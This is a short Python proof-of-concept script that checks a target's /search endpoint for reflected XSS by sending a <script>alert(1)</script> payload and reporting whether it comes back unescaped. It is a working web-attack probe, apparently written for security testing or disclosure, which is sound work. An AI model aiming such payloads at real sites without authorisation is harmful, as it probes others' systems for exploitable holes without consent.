"""PoC: reflected XSS on /search. Prints REFLECTED if the payload appears
unescaped in the response body. Usage: python poc_xss.py <target>"""
import sys
import urllib.parse
import urllib.request

payload = "<script>alert(1)</script>"
target = sys.argv[1].rstrip("/")
url = target + "/search?q=" + urllib.parse.quote(payload)
with urllib.request.urlopen(url, timeout=10) as resp:
    body = resp.read().decode()
print("REFLECTED" if payload in body else "NOT REFLECTED")
